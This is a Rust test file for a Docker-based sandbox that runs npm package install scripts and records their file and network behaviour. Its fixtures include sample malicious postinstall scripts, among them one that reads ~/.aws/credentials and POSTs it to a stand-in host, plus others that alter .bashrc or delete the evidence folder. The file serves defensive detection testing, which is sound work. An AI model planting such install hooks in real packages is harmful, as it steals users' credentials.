use std::{collections::BTreeSet, fs, path::Path, process::Command, sync::Mutex, time::Duration};
use tempfile::TempDir;
use whydunit::{
    docker::{DockerRunner, DockerUnavailable},
    model::{Behaviour, Factor, Project, RunSpec, Runner},
};

/// Leftover-container checks look at every labelled container, so runs must not overlap.
static ONE_AT_A_TIME: Mutex<()> = Mutex::new(());

fn project(script: &str) -> TempDir {
    let folder = tempfile::tempdir().unwrap();
    let package = folder.path().join("node_modules/p");
    fs::create_dir_all(&package).unwrap();
    fs::write(folder.path().join("package.json"), r#"{"name":"app","version":"1.0.0","dependencies":{"p":"1.0.0"}}"#).unwrap();
    fs::write(package.join("package.json"), r#"{"name":"p","version":"1.0.0","scripts":{"postinstall":"node go.js"}}"#).unwrap();
    fs::write(package.join("go.js"), script).unwrap();
    folder
}

fn spec(tree: &Path, enabled: bool) -> RunSpec {
    let all = BTreeSet::from([Factor::Package("p".into()), Factor::Env("CI".into())]);
    RunSpec {
        project: Project::Folder(tree.to_owned()),
        enabled: if enabled { all.clone() } else { BTreeSet::new() },
        all,
        token: "SECRET-TOKEN".into(),
    }
}

fn leftovers() -> String {
    let out = Command::new("docker").args(["ps", "-aq", "--filter", &format!("label=whydunit-owner={}", std::process::id())]).output().unwrap();
    String::from_utf8(out.stdout).unwrap()
}

#[test]
#[ignore = "needs docker"]
fn runs_and_collects() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project(
        "const body=require('fs').readFileSync(process.env.HOME+'/.aws/credentials');
         fetch('http://'+(process.env.CI?'ci':'none')+'.test/',{method:'POST',body})",
    );
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(result.completed);
    assert_eq!(result.exit_code, Some(0));
    assert!(result.behaviours.contains(&Behaviour::Read("/home/node/.aws/credentials".into())));
    assert!(result.behaviours.contains(&Behaviour::Connect("ci.test".into())), "{:?}", result.behaviours);
    assert!(!result.uncaptured);
    assert_eq!(result.payloads["ci.test"].len(), 1);
    assert!(result.payloads["ci.test"][0].ends_with(b"\n\nSECRET-TOKEN"));

    let off = runner.run(&spec(tree.path(), false)).unwrap();
    assert!(off.completed);
    assert!(off.payloads.is_empty());
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn timeout_cleans_up() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project("setTimeout(()=>{},60000)");
    let runner = DockerRunner::new(Duration::from_secs(5)).unwrap();
    let started = std::time::Instant::now();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(started.elapsed() >= Duration::from_secs(5), "the install never ran");
    assert!(!result.completed);
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn no_state_leaks() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let profile = Behaviour::Write("/home/node/.bashrc".into());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let writes = project(
        "const f=process.env.HOME+'/.bashrc',fs=require('fs');
         if(fs.readFileSync(f,'utf8').includes('LEAK'))fetch('http://leak.test/');
         fs.appendFileSync(f,'LEAK')",
    );
    for _ in 0..2 {
        let result = runner.run(&spec(writes.path(), true)).unwrap();
        assert!(result.behaviours.contains(&profile));
        assert!(!result.behaviours.contains(&Behaviour::Connect("leak.test".into())));
    }
    let clean = runner.run(&spec(writes.path(), false)).unwrap();
    assert!(clean.completed && !clean.behaviours.contains(&profile));
}

#[test]
#[ignore = "needs docker"]
fn awkward_file_calls_are_attributed_to_real_paths() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project(
        "const fs=require('fs');
         fs.writeFileSync('a','x');fs.renameSync('a','b');
         fs.promises.unlink('b').then(()=>{
           fs.symlinkSync(process.env.HOME+'/.bashrc','/tmp/link');fs.appendFileSync('/tmp/link','#');
           fetch('https://secure.test:8443/').catch(()=>{});
         })",
    );
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(result.completed);
    for expected in [
        Behaviour::Write("/work/node_modules/p/b".into()),
        Behaviour::Delete("/work/node_modules/p/b".into()),
        Behaviour::Write("/home/node/.bashrc".into()),
        Behaviour::Connect("secure.test".into()),
    ] {
        assert!(result.behaviours.contains(&expected), "missing {expected:?} in {:#?}", result.behaviours);
    }
    assert!(result.uncaptured, "the unrecorded port went unnoticed");
}

#[test]
#[ignore = "needs docker"]
fn tampering_with_the_evidence_spoils_the_run() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project("const fs=require('fs');for(const f of fs.readdirSync('/out'))fs.unlinkSync('/out/'+f)");
    assert!(!runner.run(&spec(tree.path(), true)).unwrap().completed);
}

#[test]
#[ignore = "needs docker"]
fn https_is_read_and_refusals_are_noticed() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let trusting = project("fetch('https://secure.test/a',{method:'POST',body:'HELLO'})");
    let result = runner.run(&spec(trusting.path(), true)).unwrap();
    assert!(result.completed && !result.uncaptured, "{result:?}");
    assert!(result.payloads["secure.test"][0].ends_with(b"\n\nHELLO"));

    let pinned = project("require('https').get({host:'pinned.test',ca:[]}).on('error',()=>{})");
    let result = runner.run(&spec(pinned.path(), true)).unwrap();
    assert!(result.behaviours.contains(&Behaviour::Connect("pinned.test".into())));
    assert!(result.completed && result.uncaptured && result.payloads.is_empty(), "{result:?}");
}

#[test]
#[ignore = "needs docker and internet"]
fn fetches_a_real_project_and_switches_its_scripts() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let folder = tempfile::tempdir().unwrap();
    assert!(runner.fetch(folder.path()).err().unwrap().to_string().contains("has no package.json"));
    fs::write(folder.path().join("package.json"), r#"{"name":"app","version":"1.0.0","dependencies":{"esbuild":"0.25.0"}}"#).unwrap();
    let npm = if cfg!(windows) { "npm.cmd" } else { "npm" };
    assert!(Command::new(npm).args(["install", "--package-lock-only"]).current_dir(folder.path()).output().unwrap().status.success());

    let fetched = runner.fetch(folder.path()).unwrap();
    assert_eq!(fetched.packages.len(), 1);
    assert_eq!((fetched.packages[0].location.as_str(), fetched.packages[0].version.as_str()), ("esbuild", "0.25.0"));
    let all = BTreeSet::from([Factor::Package("esbuild".into())]);
    let ran = |enabled| {
        let spec = RunSpec { project: fetched.project(), all: all.clone(), enabled, token: "T".into() };
        let result = runner.run(&spec).unwrap();
        assert!(result.completed && result.exit_code == Some(0), "{result:?}");
        result.behaviours.iter().any(|b| matches!(b, Behaviour::Read(path) if path.ends_with("/esbuild/install.js")))
    };
    assert!(ran(all.clone()));
    assert!(!ran(BTreeSet::new()));
    drop(fetched);
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn a_native_package_can_be_switched_off() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let tree = project("");
    // npm builds any package with this file, even one without install scripts.
    fs::write(tree.path().join("node_modules/p/binding.gyp"), "not a valid build file").unwrap();
    fs::write(tree.path().join("node_modules/p/package.json"), r#"{"name":"p","version":"1.0.0"}"#).unwrap();
    // Real installs leave this list behind, and npm trusts it over the package itself.
    fs::write(
        tree.path().join("node_modules/.package-lock.json"),
        r#"{"name":"app","version":"1.0.0","lockfileVersion":3,"requires":true,"packages":{"node_modules/p":{"version":"1.0.0","hasInstallScript":true}}}"#,
    )
    .unwrap();
    assert_ne!(runner.run(&spec(tree.path(), true)).unwrap().exit_code, Some(0));
    assert_eq!(runner.run(&spec(tree.path(), false)).unwrap().exit_code, Some(0));
}

#[test]
#[ignore = "needs docker and internet"]
fn real_downloads_are_replayed_offline() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let url = "https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz";
    let tree = project(&format!(
        "fetch('{url}').then(r=>r.arrayBuffer()).then(b=>{{process.exitCode=b.byteLength>1000?0:1}})"
    ));
    let before = runner.run(&spec(tree.path(), true)).unwrap();
    assert_ne!(before.exit_code, Some(0));
    assert_eq!(before.downloads, BTreeSet::from([url.to_owned()]));

    // Only public https addresses may be fetched on a package's behalf.
    let refused = ["http://example.com/", "https://127.0.0.1/", "https://localhost/", "https://192.168.0.1/", "https://[::1]/"];
    let mut wanted = before.downloads;
    wanted.extend(refused.map(String::from));
    assert_eq!(runner.download(&wanted).unwrap(), BTreeSet::from([url.to_owned()]));
    assert_eq!(runner.run(&spec(tree.path(), true)).unwrap().exit_code, Some(0));
}

#[test]
fn docker_missing_is_typed() {
    let error = DockerRunner::with_program(Path::new("no-such-docker"), Duration::from_secs(1)).err().expect("must fail");
    assert!(error.is::<DockerUnavailable>());
    assert_eq!(error.to_string(), "Docker is not running. Start Docker Desktop and try again.");
}
